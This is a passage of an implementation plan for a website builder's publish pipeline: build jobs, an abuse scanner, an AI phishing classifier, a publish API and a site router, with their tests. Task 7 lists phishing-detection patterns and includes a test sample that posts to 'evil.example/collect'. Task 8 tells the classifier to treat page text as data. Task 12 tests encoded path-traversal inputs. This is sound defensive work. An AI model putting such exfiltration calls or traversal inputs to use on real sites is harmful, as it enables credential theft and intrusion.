  ['assets/main-AB12.js', 'public, max-age=31536000, immutable'], ['robots.txt', 'public, max-age=3600'],
])('cacheControlFor(%s)', (p, v) => expect(cacheControlFor(p)).toBe(v));
it.each([['logo.png', 'image/png'], ['images/a.jpg', 'image/jpeg'], ['images/a.webp', 'image/webp'], ['logo.svg', 'image/svg+xml'], ['favicon.ico', 'image/x-icon']])('contentTypeFor(%s)', (p, v) => expect(contentTypeFor(p)).toBe(v));
it('uploads binary public files as bytes', async () => {
  const bodies: Record<string, unknown> = {}; const cf = { r2: { putObject: async (k: string, b: unknown) => { bodies[k] = b; } } } as unknown as Cf;
  await uploadDeploy(cf, 'sites/s/d', { html: '<html></html>', assets: { 'logo.png': new Uint8Array([137, 80, 78, 71]) } });
  expect(bodies['sites/s/d/logo.png']).toEqual(new Uint8Array([137, 80, 78, 71]));
});
it('uploads index and assets under prefix', async () => {
  const puts: string[] = []; const cf = { r2: { putObject: async (k: string) => { puts.push(k); } } } as unknown as Cf;
  const n = await uploadDeploy(cf, 'sites/s/d', { html: '<html></html>', assets: { 'assets/a.js': new Uint8Array([1]) } });
  expect(n).toBe(2); expect(puts.sort()).toEqual(['sites/s/d/assets/a.js', 'sites/s/d/index.html']);
});
```

`BUILD_DEPS_BASE` in tests points at the worker package's own `node_modules` (add `tailwindcss`, `@tailwindcss/node` and `@tailwindcss/oxide` as worker dependencies).

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/worker test build/`
Expected: FAIL.

- [ ] **Step 3: Implement the three modules** to the interfaces above.

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/worker test build/`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add apps/worker
git commit -m "feat(worker): add tailwind compile, meta tags and R2 upload helpers"
```

---

### Task 7: `@vb/abuse` static scan and brand list

**Files:**
- Create: `packages/abuse/{package.json,tsconfig.json}`, `src/brands.ts`, `src/text.ts`, `src/static-scan.ts`, `src/index.ts`
- Test: `packages/abuse/src/static-scan.test.ts`, `src/text.test.ts`

**Interfaces:**
- Consumes: `PlanId`.
- Produces: `RuleId`, `ScanInput`, `ScanFinding` (spec 8.8). `BRANDS: readonly string[]` (exact list in spec 13.2). `staticScan(input: ScanInput, opts?: { dataHost?: string }): ScanFinding[]` (`dataHost` defaults to `data.virtuosobuild.com`). `extractText(input: ScanInput): string` — the HTML with tags removed, plus every JS string literal of 3 or more characters that contains a letter, joined by newlines, cut to 20,000 characters.

Rule details (spec 13.2 decides *when*; these decide *how* on minified output). `haystack = html + '\n' + js`, matched case-insensitively. Each rule emits at most one finding, with `evidence` set to 80 characters around the first match.
- `password_field`: `/type\s*[:=]\s*["']password["']|autocomplete\s*[:=]\s*["']current-password["']/`. A match is skipped if `data-vb-auth` appears in the 2,000 characters before it.
- `card_field`: `/autocomplete\s*[:=]\s*["']cc-number["']/`, or `/card number|\bcvv\b|\bcvc\b|expiry date/` with `/<input|["']input["']/` within 300 characters either side.
- `brand_impersonation`: for each brand (whole-word, case-insensitive), it fires when the brand appears in the HTML `<title>`, within 300 characters after `"h1"` or `<h1`, or within 300 characters of `<form|["']form["']|<input|["']input["']`. It is skipped when `projectName.toLowerCase()` includes `brand.toLowerCase()`.
- `seed_phrase`: `/seed phrase|recovery phrase|secret recovery|private key|12-word|24-word/`.
- `external_form`: absolute URLs (`https?://[^\s"'`)]+`) found within 40 characters after `action`, `fetch(`, `XMLHttpRequest`/`.open(` or `sendBeacon(`, whose host is not `dataHost`. Severity is `high` on `free`, `low` otherwise.
- `obfuscation` (low): `/\beval\(|new Function\(|document\.write\(/`, or `atob(` followed by a string literal of 200 or more characters.
- `instant_redirect`: `<meta http-equiv="refresh"` with a `url=` pointing outside, or `/location\.(replace\(|href\s*=)\s*["']https?:\/\//`.

- [ ] **Step 1: Write the failing tests**

```ts
const base = { plan: 'free' as const, projectName: 'My Bakery', html: '<html><head><title>Bakery</title></head><body></body></html>' };
it('finds nothing in a plain page', () => expect(staticScan({ ...base, js: 'jsx("h1",{children:"Fresh bread"})' })).toEqual([]));
it('flags compiled password input', () => {
  expect(staticScan({ ...base, js: 'jsx("input",{type:"password"})' }).map((f) => f.rule)).toEqual(['password_field']);
});
it('ignores password inside the sdk auth component', () => {
  expect(staticScan({ ...base, js: 'jsx("div",{"data-vb-auth":true,children:jsx("input",{type:"password"})})' })).toEqual([]);
});
it('flags brand in title and skips when project is named after the brand', () => {
  const html = '<html><head><title>PayPal Login</title></head></html>';
  expect(staticScan({ ...base, html, js: '' })[0]).toMatchObject({ rule: 'brand_impersonation', severity: 'high' });
  expect(staticScan({ ...base, html, js: '', projectName: 'PayPal fan club' })).toEqual([]);
});
it('external_form is high on free and low on paid; data host allowed', () => {
  const js = 'fetch("https://evil.example/collect",{method:"POST"})';
  expect(staticScan({ ...base, js })[0]).toMatchObject({ rule: 'external_form', severity: 'high' });
  expect(staticScan({ ...base, plan: 'pro', js })[0]).toMatchObject({ severity: 'low' });
  expect(staticScan({ ...base, js: 'fetch("https://data.virtuosobuild.com/v1/apps/x")' })).toEqual([]);
});
it('flags seed phrase, card words near inputs, redirects and eval', () => {
  expect(staticScan({ ...base, js: '"Enter your 12-word recovery phrase"' }).map((f) => f.rule)).toContain('seed_phrase');
  expect(staticScan({ ...base, js: 'jsx("label",{children:"Card number"}),jsx("input",{})' }).map((f) => f.rule)).toContain('card_field');
  expect(staticScan({ ...base, js: 'location.replace("https://x.example")' }).map((f) => f.rule)).toContain('instant_redirect');
  expect(staticScan({ ...base, js: 'eval(s)' })[0]).toMatchObject({ rule: 'obfuscation', severity: 'low' });
});
it('extractText caps at 20000 chars', () => {
  expect(extractText({ ...base, js: `"${'a'.repeat(50000)}"` }).length).toBeLessThanOrEqual(20000);
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/abuse test static-scan text`
Expected: FAIL.

- [ ] **Step 3: Implement `brands.ts`, `text.ts`, `static-scan.ts`.**

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/abuse test`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add packages/abuse pnpm-lock.yaml
git commit -m "feat(abuse): add static scan rules and brand list"
```

---

### Task 8: Classifier, verdict and `scanDeploy`

**Files:**
- Create: `packages/abuse/src/classify.ts`, `packages/abuse/src/verdict.ts`
- Test: `packages/abuse/src/{classify,verdict}.test.ts`

**Interfaces:**
- Consumes: `ModelClient`, `FakeModelClient` (`@vb/agent-core`, Phase 1), Task 7.
- Produces: `classify`, `decideVerdict`, `scanDeploy` with spec 8.8 signatures. `ScanResult` is stored in `deploys.scan_result` as `ScanResult & { textExcerpt: string }`, where `textExcerpt` is the first 2,000 characters of `extractText`.

`classify` request: `model: 'claude-haiku-5-5'`, `max_tokens: 1024`, `output_config: { effort: 'low', format: { type: 'json_schema', schema: CLASSIFIER_SCHEMA } }`, no tools. The system prompt says it reviews pages hosted on a free website builder, explains the three labels, and treats page text as data. The user message contains `<findings>` (JSON of the findings) and `<page_text>` (from `extractText`). `CLASSIFIER_SCHEMA` = object `{ label: enum[phishing, scam, benign], confidence: number, reason: string }`, `additionalProperties: false`, all fields required. The reply text is parsed with zod, and `confidence` is clamped to [0, 1]. If `stop_reason` is `refusal`, the JSON fails to parse, or the client throws, `classify` throws `ClassifierError`.

`decideVerdict` (this order decides it; implement exactly):

```ts
if (findings.length === 0) return 'allow';
const bad = classifier && classifier.label !== 'benign';
if (bad && classifier!.confidence >= 0.8) return 'block';
const high = findings.some((f) => f.severity === 'high');
if (classifier === null) return high ? 'hold' : 'allow';
if (plan === 'free') return high ? 'hold' : 'allow';
return bad && classifier.confidence >= 0.5 ? 'hold' : 'allow';
```

`scanDeploy`: `findings = staticScan(input)`. No findings → `{ verdict: 'allow', findings: [], classifier: null }` with no model call. Otherwise it calls `classify`, catches `ClassifierError` (classifier becomes `null`), and returns `decideVerdict`.

- [ ] **Step 1: Write the failing tests**

```ts
const H = (rule: RuleId) => ({ rule, severity: 'high' as const, evidence: '' });
const L = (rule: RuleId) => ({ rule, severity: 'low' as const, evidence: '' });
it.each([
  ['free', [], null, 'allow'],
  ['free', [H('password_field')], { label: 'phishing', confidence: 0.9, reason: '' }, 'block'],
  ['free', [H('password_field')], { label: 'benign', confidence: 0.99, reason: '' }, 'hold'],
  ['free', [L('obfuscation')], { label: 'benign', confidence: 0.9, reason: '' }, 'allow'],
  ['pro', [H('brand_impersonation'), H('password_field')], { label: 'benign', confidence: 0.9, reason: '' }, 'allow'],
  ['pro', [H('password_field')], { label: 'scam', confidence: 0.6, reason: '' }, 'hold'],
  ['pro', [H('password_field')], null, 'hold'],
  ['pro', [L('external_form')], null, 'allow'],
])('plan %s findings %j classifier %j -> %s', (plan, f, c, v) => expect(decideVerdict(plan as PlanId, f, c as never)).toBe(v));

it('scanDeploy does not call the model when there are no findings', async () => {
  const model = new FakeModelClient([]); // throws if called
  expect((await scanDeploy(model, CLEAN)).verdict).toBe('allow');
});
it('scanDeploy holds when classifier refuses', async () => {
  const model = FakeModelClient.refusal();
  const r = await scanDeploy(model, { ...CLEAN, js: 'jsx("input",{type:"password"})' });
  expect(r).toMatchObject({ verdict: 'hold', classifier: null });
});
it('classify sends haiku with json schema and parses the result', async () => {
  const model = FakeModelClient.text('{"label":"phishing","confidence":1.4,"reason":"fake bank login"}');
  const v = await classify(model, CLEAN, [H('brand_impersonation')]);
  expect(v).toEqual({ label: 'phishing', confidence: 1, reason: 'fake bank login' });
  expect(model.lastParams.model).toBe('claude-haiku-5-5');
  expect(model.lastParams.output_config.format.type).toBe('json_schema');
});
```

(If Phase 1's `FakeModelClient` lacks the `text()`, `refusal()` or `lastParams` helpers, add them in `packages/agent-core/test/fake-model.ts` as part of this task.)

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/abuse test classify verdict`
Expected: FAIL.

- [ ] **Step 3: Implement `classify.ts` and `verdict.ts`.**

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/abuse test`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add packages/abuse packages/agent-core/test
git commit -m "feat(abuse): add Haiku classifier and publish verdict"
```

---

### Task 9: `deploy.build` job

**Files:**
- Create: `apps/worker/src/jobs/deploy-build.ts`
- Modify: `apps/worker/src/deps.ts`, `apps/worker/src/jobs/index.ts`, `apps/worker/src/index.ts`
- Test: `apps/worker/src/jobs/deploy-build.test.ts`

**Interfaces:**
- Consumes: Tasks 1–8; `readFiles`, `getCurrentFiles` / `project_versions.manifest` (`@vb/project-fs`); `createBundler`; `createAnthropicModelClient`; `templates`.
- Produces:
  - `WorkerDeps` gains `cf: Cf`, `model: ModelClient`, `bundler: ReturnType<typeof createBundler>`, `env: { SITES_ROOT_DOMAIN: string; PUBLIC_WEB_URL: string; PUBLIC_DATA_URL: string; VB_BUILD_DEPS_DIR: string; ADMIN_ALERT_EMAILS: string[] }`.
  - `runDeployBuild(deps: WorkerDeps, data: { deployId: string }): Promise<DeployStatus>` — registered for `JOBS.deployBuild` with `retryLimit: 0`.

Algorithm (order matters):
1. Load the deploy joined with site, project, workspace and version. If `deploy.status !== 'queued'`, return the current status (idempotent).
2. Set `building`. Read the files from the version manifest. Parse `vb.config.json` (`{}` when invalid).
3. `bundle({ mode: 'production', files, defines: { __VB_APP_ID__: JSON.stringify(projectId), __VB_DATA_URL__: JSON.stringify(env.PUBLIC_DATA_URL) } })`. The bundler's `compileCss` is `(f) => compileTailwind(f, VB_BUILD_DEPS_DIR + '/..')`. If `!ok`, set `failed`, store `error = errors.map(e => \`${e.path}:${e.line} ${e.message}\`).join('\n')`, and return.
4. `html = applyMeta(out.html, config)`. Set `scanning`. `scan = scanDeploy(model, { html, js: out.js, plan, projectName })`. Store `scan_result` with `textExcerpt`.
5. `block`: deploy → `blocked`, site → `blocked`, `syncSiteHosts`, email the owner `deployBlocked`, `finished_at`. Return.
6. `prefix = sites/{siteId}/{deployId}`. Upload with `uploadDeploy`. Set `r2_prefix`.
7. `hold`: deploy → `held`. Site status → `held` only if it is not `live`. `syncSiteHosts`. Email the owner `deployHeld` and every `ADMIN_ALERT_EMAILS` address `adminHeldAlert` (`reviewUrl = ${PUBLIC_WEB_URL}/admin/moderation`). Return.
8. `allow`: `activateDeploy`. Return `live` or `superseded`.
9. Any thrown error: deploy → `failed`, `error = err.message`. Report to Sentry. Do not rethrow.

- [ ] **Step 1: Write the failing tests** (PGlite DB, real bundler + native esbuild, fake `cf` recording calls, `FakeModelClient`)

```ts
it('template project publishes as allow', async () => {
  const { deployId, siteId } = await seedQueuedDeploy(db, { plan: 'free', files: TEMPLATE_FILES });
  expect(await runDeployBuild(deps, { deployId })).toBe('live');
  const d = await getDeploy(db, deployId);
  expect(d.scanResult.findings.filter((f) => f.severity === 'high')).toEqual([]);
  expect(cfCalls.r2Keys).toContain(`sites/${siteId}/${deployId}/index.html`);
  expect(cfCalls.kvPuts[0]).toMatchObject({ host: `${SUB}.vbsite.test`, entry: { status: 'live', plan: 'free' } });
});
it('marks failed with file and line on bundle error', async () => {
  const { deployId } = await seedQueuedDeploy(db, { files: { ...TEMPLATE_FILES, 'src/App.tsx': 'export default (' } });
  expect(await runDeployBuild(deps, { deployId })).toBe('failed');
  expect((await getDeploy(db, deployId)).error).toMatch(/^src\/App\.tsx:1 /);
});
it('holds a free phishing-looking page and keeps the old deploy live', async () => {
  // site already live with d0; new deploy has PayPal title + password input; classifier returns benign 0.9
  expect(await runDeployBuild(deps, { deployId: d1 })).toBe('held');
  expect((await getSite(db, siteId)).status).toBe('live');
  expect((await getSite(db, siteId)).liveDeployId).toBe(d0);
  expect(mailer.sent.map((m) => m.subject)).toContain('Your site is under review');
});
it('blocks on confident phishing and writes blocked host entry', async () => { /* classifier phishing 0.95 → 'blocked', kv entry status 'blocked', no R2 upload */ });
it('is idempotent for a non-queued deploy', async () => { /* status 'live' → returns 'live', no cf calls */ });
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/worker test deploy-build`
Expected: FAIL.

- [ ] **Step 3: Implement `runDeployBuild`.** Extend `WorkerDeps`, build deps from env in `apps/worker/src/index.ts`, and register the job in `registerJobs` with `boss.work(JOBS.deployBuild, { batchSize: 1 }, ...)`.

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/worker test`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add apps/worker
git commit -m "feat(worker): add deploy.build job with scan, upload and activation"
```

---

### Task 10: Publish API, subdomain rules and deploy status

**Files:**
- Create: `apps/web/src/server/queue.ts`, `apps/web/src/server/sites/subdomain.ts`, `apps/web/src/server/sites/publish.ts`
- Create: `apps/web/src/app/api/projects/[projectId]/publish/route.ts`, `apps/web/src/app/api/deploys/[deployId]/route.ts`, `apps/web/src/app/api/projects/[projectId]/site/route.ts`
- Modify: `apps/web/src/server/deps.ts` (adds `boss`, `cf`)
- Test: `apps/web/src/server/sites/{subdomain,publish}.test.ts`

**Interfaces:**
- Consumes: `assertCan`, `PLANS`, `LimitError` (`@vb/billing`); `JOBS` (`@vb/shared`); `requireUser`, `requireWorkspace`, `jsonError`, `ForbiddenError`, `NotFoundError`.
- Produces:
  - `getBoss(): Promise<PgBoss>` — a lazy singleton, `new PgBoss({ connectionString: DATABASE_URL, supervise: false, schedule: false })`, started once. `getDeps()` gains `boss` and `cf`.
  - `RESERVED_SUBDOMAINS: ReadonlySet<string>` — `www, app, api, admin, preview, cdn, cname, data, agent, mail, email, smtp, status, docs, help, support, blog, dashboard, login, signup, auth, account, billing, static, assets, files, ns1, ns2, test, staging, dev, virtuoso, virtuosobuild, vb`.
  - `validateSubdomain(input: string): { ok: true; value: string } | { ok: false; reason: 'format' | 'reserved' }` — trims and lowercases first.
  - `publishProject(deps: { db: Db; boss: PgBoss }, args: { user: SessionUser; workspace: WorkspaceRow; projectId: string; subdomain: string }): Promise<{ siteId: string; deployId: string }>`. Checks in this order: project belongs to the workspace (else `NotFoundError`); `user.emailVerified` (else `LimitError('email_unverified', null, …)`); `validateSubdomain` (else a zod-style `bad_request`); when the project has no site yet, `assertCan(plan, { kind: 'siteCount', current: <sites with status not in (draft, unpublished)> })`; subdomain taken by another project → `ConflictError` (409, `conflict`); project has no `current_version_id` → `bad_request`. Then it upserts the site (changing the subdomain deletes the old KV key through `cf.kv.deleteHost` and is only allowed when the site is not `blocked`; blocked → `ForbiddenError`). It inserts a `queued` deploy for `current_version_id`, sends `JOBS.deployBuild` `{ deployId }` with `singletonKey: deployId`, and returns the IDs.
  - `GET /api/deploys/:deployId` → `{ id, status, error, url, findings: { rule }[] }` (member only). `url` is `https://<subdomain>.<SITES_ROOT_DOMAIN>` when `live`, else `null`. Rule names are returned without evidence.
  - `GET /api/projects/:projectId/site` → `{ site: { id, subdomain, status, url } | null, lastDeploy: { id, status } | null, domains: { id, hostname, status }[] }`.

`ConflictError` is added to `apps/web/src/server/http.ts` and maps to 409 `conflict`.

- [ ] **Step 1: Write the failing tests**

```ts
it.each([['My-Site', 'my-site'], ['  shop1 ', 'shop1']])('accepts %s', (i, v) => expect(validateSubdomain(i)).toEqual({ ok: true, value: v }));
it.each([['a', 'format'], ['-ab', 'format'], ['ab-', 'format'], ['a_b', 'format'], ['x'.repeat(33), 'format'], ['admin', 'reserved'], ['preview', 'reserved']])(
  'rejects %s', (i, r) => expect(validateSubdomain(i)).toEqual({ ok: false, reason: r }));

it('queues a deploy and creates the site', async () => {
  const r = await publishProject({ db, boss }, { user, workspace, projectId, subdomain: 'Bakery' });
  expect(await getSite(db, r.siteId)).toMatchObject({ subdomain: 'bakery', status: 'draft' });
  expect(boss.sent).toEqual([{ name: 'deploy.build', data: { deployId: r.deployId }, options: { singletonKey: r.deployId } }]);
});
it('rejects unverified email', async () => {
  await expect(publishProject({ db, boss }, { user: { ...user, emailVerified: false }, workspace, projectId, subdomain: 'ok1' }))
    .rejects.toMatchObject({ code: 'email_unverified' });
});
it('enforces free site limit of 1', async () => {
  await seedLiveSite(db, workspace.id);
  await expect(publishProject({ db, boss }, { user, workspace, projectId: otherProjectId, subdomain: 'second' }))
    .rejects.toMatchObject({ code: 'site_limit', requiredPlan: 'starter' });
});
it('republishing an existing site does not count against the limit', async () => { /* same project twice → two deploys, one site */ });
it('returns 409 when subdomain belongs to another project', async () => { /* expect ConflictError */ });
```

`boss` in tests is a fake `{ send: (name, data, options) => { sent.push({ name, data, options }); return 'job-id'; }, sent: [] }`.

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/web test sites/`
Expected: FAIL.

- [ ] **Step 3: Implement the modules and route handlers.** Route handlers parse the body with zod (`{ subdomain: z.string().max(64) }`), call `requireUser` and `requireWorkspace`, and return `jsonError(err)` on throw.

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/web test sites/ && pnpm --filter @vb/web typecheck`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add apps/web
git commit -m "feat(web): add publish API, subdomain rules and deploy status"
```

---

### Task 11: Publish dialog and deploy polling UI

**Files:**
- Create: `apps/web/src/components/publish/publish-dialog.tsx`, `apps/web/src/components/publish/use-deploy-status.ts`
- Modify: the editor top bar from Phase 1 (`apps/web/src/app/p/[projectId]/editor-header.tsx`) to add the Publish button
- Test: `apps/web/src/components/publish/{use-deploy-status,publish-dialog}.test.tsx`

**Interfaces:**
- Consumes: Task 10 routes; Phase 2 `UpgradeDialog` (opens on `ApiErrorBody.error.code` in `LimitCode` with `requiredPlan`).
- Produces:
  - `useDeployStatus(deployId: string | null, opts?: { intervalMs?: number }): { status: DeployStatus | null; url: string | null; error: string | null; findings: string[] }` — polls `GET /api/deploys/:id` every 2,000 ms (default) until status is one of `live | held | failed | blocked | superseded`, then stops. It also stops on unmount.
  - `<PublishDialog projectId={string} />` — loads `/api/projects/:id/site`. The subdomain field shows `.<root domain>` as a suffix and checks the regex client-side as the user types. The button reads "Publish", or "Update" when the site is already live. Status lines while polling: `queued`/`building` → "Building your site…", `scanning` → "Running safety checks…", `live` → "Your site is live" + link + copy button, `held` → "Your site is under review. We'll email you within 24 hours.", `blocked` → "This site can't be published because it looks like it could trick visitors.", `failed` → "The build failed" + the first error line + a "Fix it" button that sends `Fix this build error:\n<error>` to the chat (uses the Phase 1 `sendChatMessage` action).

- [ ] **Step 1: Write the failing tests** (Vitest + Testing Library + fake timers + `msw`)

```ts
it('polls until live then stops', async () => {
  server.use(seq('/api/deploys/d1', [{ status: 'building' }, { status: 'scanning' }, { status: 'live', url: 'https://a.vbsite.test' }]));
  const { result } = renderHook(() => useDeployStatus('d1', { intervalMs: 10 }));
  await waitFor(() => expect(result.current.status).toBe('live'));
  const count = requestCount('/api/deploys/d1');
  await sleep(50);
  expect(requestCount('/api/deploys/d1')).toBe(count);
});
it('opens the upgrade dialog on site_limit', async () => {
  server.use(http.post('/api/projects/p1/publish', () => HttpResponse.json({ error: { code: 'site_limit', message: 'x', requiredPlan: 'starter' } }, { status: 402 })));
  render(<PublishDialog projectId="p1" />); await user.type(screen.getByLabelText('Subdomain'), 'shop'); await user.click(screen.getByRole('button', { name: 'Publish' }));
  expect(await screen.findByText(/Starter/)).toBeVisible();
});
it('shows the review message when held', async () => { /* expect text "under review" */ });
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/web test components/publish`
Expected: FAIL.

- [ ] **Step 3: Implement the hook and dialog** with `@vb/ui` `Dialog`, `Input`, `Button`.

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/web test components/publish`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add apps/web
git commit -m "feat(web): add publish dialog with deploy status polling"
```

---

### Task 12: Site router — host lookup, paths, status pages, R2 serving, preview host

**Files:**
- Create: `apps/site-router/{package.json,tsconfig.json,vitest.config.ts,wrangler.jsonc}`, `src/index.ts`, `src/env.ts`, `src/handler.ts`, `src/paths.ts`, `src/pages.ts`
- Test: `apps/site-router/test/{paths,handler}.test.ts`

**Interfaces:**
- Consumes: `HostEntry` (type only, imported from `@vb/cloudflare/types`, a types-only entry, so no Node code goes into the Worker bundle).
- Produces:
  - `interface Env { SITES: R2Bucket; HOSTS: KVNamespace; VISITS: AnalyticsEngineDataset; ROOT_DOMAIN: string; PREVIEW_HOST: string; WEB_URL: string }`
  - `normalizeHost(host: string | null): string | null` — lowercases, drops the port and one trailing dot.
  - `resolvePath(pathname: string): { ok: true; candidates: string[] } | { ok: false }` — the algorithm below.
  - `statusPage(kind: 'not_found' | 'blocked' | 'held' | 'sleeping', webUrl: string): Response`
  - `handleRequest(req: Request, env: Env, ctx: ExecutionContext): Promise<Response>`

`resolvePath` algorithm:
1. Return `{ ok: false }` if `decodeURIComponent` throws.
2. `p = decodeURIComponent(pathname)`. If `p` contains `\0` or `\\`, or any segment of `p.split('/')` is `.` or `..`, return `{ ok: false }`.
3. Strip leading `/`. Empty string → `['index.html']`.
4. Ends with `/` → `[p + 'index.html', 'index.html']`.
5. Last segment contains `.` → `[p]` (no fallback).
6. Otherwise → `[p + '/index.html', 'index.html']` (prerendered route first, then SPA fallback).

`handleRequest`:
1. `GET` and `HEAD` only (others → 405). `host = normalizeHost(req.headers.get('host'))`.
2. If `host === env.PREVIEW_HOST`: serve only `/frame.html` from R2 key `_preview/frame.html` with `content-type: text/html; charset=utf-8`, `cache-control: no-cache`, and `content-security-policy: frame-ancestors ${env.WEB_URL}`. Any other path → 404.
3. `entry = await env.HOSTS.get(host, 'json')`. Missing → `statusPage('not_found')`. Status `blocked`/`held`/`sleeping` → the matching status page.
4. `resolvePath` fails → 400. Try each candidate with `env.SITES.get(entry.deployPrefix + '/' + key)` until one exists. None → `statusPage('not_found')`.
5. Response headers: `content-type` and `cache-control` from the object's `httpMetadata`, `etag`, `x-content-type-options: nosniff`, `referrer-policy: strict-origin-when-cross-origin`. `HEAD` returns no body. `If-None-Match` equal to the etag → 304.
6. HTML responses go through Task 13's `finalizeHtml(res, entry, host, req, env, ctx)` (in this task it returns `res` unchanged).

Status pages are small self-contained HTML (inline CSS, no scripts). Copy: not_found "There's no site here yet." + link to `WEB_URL`; blocked "This site was taken down for breaking our rules."; held "This site is being reviewed. Check back soon."; sleeping "This site is asleep. If it's yours, sign in and republish it to wake it up." + link to `${WEB_URL}/dashboard`.

- [ ] **Step 1: Write the failing tests** (`@cloudflare/vitest-pool-workers`, `SELF.fetch` / `env` from `cloudflare:test`, miniflare R2/KV/AE bindings set in `vitest.config.ts`)

```ts
describe('resolvePath', () => {
  it.each([
    ['/', ['index.html']], ['/about', ['about/index.html', 'index.html']], ['/about/', ['about/index.html', 'index.html']],
    ['/assets/main-AB.js', ['assets/main-AB.js']], ['/robots.txt', ['robots.txt']],
  ])('%s', (p, c) => expect(resolvePath(p)).toEqual({ ok: true, candidates: c }));
  it.each(['/%2e%2e/x/index.html', '/..%2f..%2fx', '/a/../b', '/%E0%A4%A'])('rejects %s', (p) => expect(resolvePath(p)).toEqual({ ok: false }));
});

describe('handleRequest', () => {
  beforeEach(async () => {
    await env.HOSTS.put('acme.vbsite.test', JSON.stringify({ siteId: S, deployPrefix: `sites/${S}/d1`, plan: 'pro', status: 'live' }));
    await env.SITES.put(`sites/${S}/d1/index.html`, '<html><body>Hi</body></html>', { httpMetadata: { contentType: 'text/html; charset=utf-8', cacheControl: 'no-cache' } });
    await env.SITES.put(`sites/${S}/d1/assets/a.js`, 'x', { httpMetadata: { contentType: 'text/javascript; charset=utf-8', cacheControl: 'public, max-age=31536000, immutable' } });
  });
  it('serves index for root and SPA routes', async () => {
    for (const p of ['/', '/pricing/plans']) {
      const r = await SELF.fetch(`https://acme.vbsite.test${p}`);
      expect(r.status).toBe(200); expect(await r.text()).toContain('Hi');
    }
  });
  it('serves site for uppercase host with trailing dot', async () => {
    const r = await SELF.fetch('https://x/', { headers: { host: 'ACME.vbsite.test.' } });
    expect(r.status).toBe(200);
  });
  it('404s a missing asset with an extension instead of falling back', async () => {
    expect((await SELF.fetch('https://acme.vbsite.test/assets/missing.js')).status).toBe(404);
  });
  it('rejects encoded dot-dot paths', async () => {
    expect((await SELF.fetch('https://acme.vbsite.test/%2e%2e/other/index.html')).status).toBe(400);
  });
  it.each([['blocked', 451], ['held', 503], ['sleeping', 503]])('status %s -> %i', async (status, code) => {
    await env.HOSTS.put('acme.vbsite.test', JSON.stringify({ siteId: S, deployPrefix: '', plan: 'free', status }));
    expect((await SELF.fetch('https://acme.vbsite.test/')).status).toBe(code);
  });
  it('unknown host -> 404 page', async () => expect((await SELF.fetch('https://nope.vbsite.test/')).status).toBe(404));
  it('serves the preview frame only on the preview host', async () => {
    await env.SITES.put('_preview/frame.html', '<html>frame</html>');
    const r = await SELF.fetch('https://preview.vbsite.test/frame.html');
    expect(r.status).toBe(200); expect(r.headers.get('content-security-policy')).toBe('frame-ancestors https://virtuosobuild.test');
    expect((await SELF.fetch('https://preview.vbsite.test/other')).status).toBe(404);
  });
  it('returns 304 on matching etag and 405 on POST', async () => { /* … */ });
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/site-router test`
Expected: FAIL.

- [ ] **Step 3: Implement `paths.ts`, `pages.ts`, `handler.ts`, `index.ts`** (`export default { fetch: handleRequest } satisfies ExportedHandler<Env>`). Test vars in `vitest.config.ts`: `ROOT_DOMAIN=vbsite.test`, `PREVIEW_HOST=preview.vbsite.test`, `WEB_URL=https://virtuosobuild.test`.

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/site-router test`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add apps/site-router pnpm-lock.yaml
git commit -m "feat(site-router): serve published sites from R2 by host with status pages"
```

---

### Task 13: Site router — badge, free CSP, visit counting

**Files:**
- Create: `apps/site-router/src/badge.ts`, `apps/site-router/src/csp.ts`, `apps/site-router/src/finalize.ts`
- Modify: `apps/site-router/src/handler.ts`
- Test: `apps/site-router/test/finalize.test.ts`

**Interfaces:**
- Produces:
  - `BADGE_HTML: string` (verbatim from spec 12.2, with `{{host}}` still in place)
  - `FREE_CSP: string` (verbatim from spec 12.2). Its `style-src` includes `https://fonts.googleapis.com` and its `font-src *` covers `fonts.gstatic.com`, so Phase 1.5 brand fonts load on free sites.
  - `finalizeHtml(res: Response, entry: HostEntry, host: string, req: Request, env: Env, ctx: ExecutionContext): Response` — for `plan === 'free'`: runs `HTMLRewriter` with `on('body', { element(el) { el.append(badge, { html: true }) } })`, where `badge = BADGE_HTML.replace('{{host}}', encodeURIComponent(host))`, and sets `content-security-policy: FREE_CSP`. For every plan, on a 200 HTML response it calls `ctx.waitUntil(Promise.resolve(env.VISITS.writeDataPoint({ blobs: [entry.siteId, String(req.cf?.country ?? 'XX')], indexes: [entry.siteId] })))`. It never throws when `writeDataPoint` fails.

- [ ] **Step 1: Write the failing tests**

```ts
it('injects the badge once and sets CSP on free plan', async () => {
  await putHost('free1.vbsite.test', { plan: 'free' });
  const r = await SELF.fetch('https://free1.vbsite.test/');
  const html = await r.text();
  expect(html.match(/id="vb-badge"/g)).toHaveLength(1);
  expect(html).toContain('report?host=free1.vbsite.test');
  expect(html.indexOf('vb-badge')).toBeLessThan(html.indexOf('</body>'));
  expect(r.headers.get('content-security-policy')).toBe(FREE_CSP);
  expect(FREE_CSP).toContain("style-src 'self' 'unsafe-inline' https://fonts.googleapis.com");
});
it('does not inject badge or CSP on paid plans', async () => {
  await putHost('pro1.vbsite.test', { plan: 'pro' });
  const r = await SELF.fetch('https://pro1.vbsite.test/');
  expect(await r.text()).not.toContain('vb-badge');
  expect(r.headers.get('content-security-policy')).toBeNull();
});
it('does not touch non-HTML assets', async () => {
